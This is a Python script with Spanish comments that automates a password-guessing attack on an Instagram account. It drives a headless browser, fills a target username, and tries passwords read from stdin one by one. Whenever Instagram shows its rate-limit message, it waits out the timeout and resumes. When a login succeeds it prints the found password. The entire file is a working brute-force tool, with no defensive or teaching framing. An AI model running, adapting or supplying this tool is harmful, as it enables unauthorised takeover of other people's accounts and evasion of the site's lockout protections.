#!/bin/python
from splinter import Browser
import time
import sys

wait_time = (11 * 60 + 35)  # 11 minutos y 35 segundos
problem_logging_in = "There was a problem logging you into Instagram. Please try again soon."

def logInSuccess(browser):
    user_err_msg = "The username you entered doesn't belong to an account. Please check your username and try again."
    pass_err_msg = "Sorry, your password was incorrect. Please double-check your password."
    return not(browser.is_text_present(user_err_msg) or browser.is_text_present(pass_err_msg))

correctPassword = None
account_username = sys.argv[1]

with Browser('firefox', headless=True) as browser:
    browser.visit('https://www.instagram.com')

    # Esperar que el botón "Log in" inicial aparezca y hacer click para mostrar el formulario
    timeout = 15
    start_time = time.time()
    while True:
        try:
            login_button = browser.find_by_text("Log in").first
            if login_button.visible:
                login_button.click()
                break
        except Exception:
            pass
        if time.time() - start_time > timeout:
            print("Timeout esperando el botón inicial 'Log in'")
            sys.exit(1)
        time.sleep(0.5)

    username_form = browser.find_by_name('username').first
    password_form = browser.find_by_name('password').first

    username_form.fill(account_username)

    for password in sys.stdin:
        password = password.strip()  # Limpiar saltos de línea y espacios

        if len(password) < 6:
            print('Skipping password: ' + password)
            continue

        print('Testing password: ' + password)
        password_form.clear()
        password_form.fill(password)

        # Esperar que el botón 'Log in' esté visible antes de intentar hacer click
        timeout = 15
        start_time = time.time()
        while True:
            try:
                login_button = browser.find_by_text('Log in').first
                if login_button.visible:
                    break
            except Exception:
                pass
            if time.time() - start_time > timeout:
                print("Timeout esperando el botón de Log in")
                sys.exit(1)
            time.sleep(0.5)

        # Usar JavaScript para hacer click forzado en el botón
        browser.evaluate_script("arguments[0].click();", login_button._element)

        if browser.is_text_present(problem_logging_in):
            print('Waiting for timeout to end.')
            time.sleep(wait_time)
            print('Timeout has ended, resuming.')
        elif logInSuccess(browser):
            correctPassword = password
            break

    if correctPassword is None:
        print("Unable to find correct password.")
    else:
        print("Password for username: " + account_username + " = " + correctPassword)
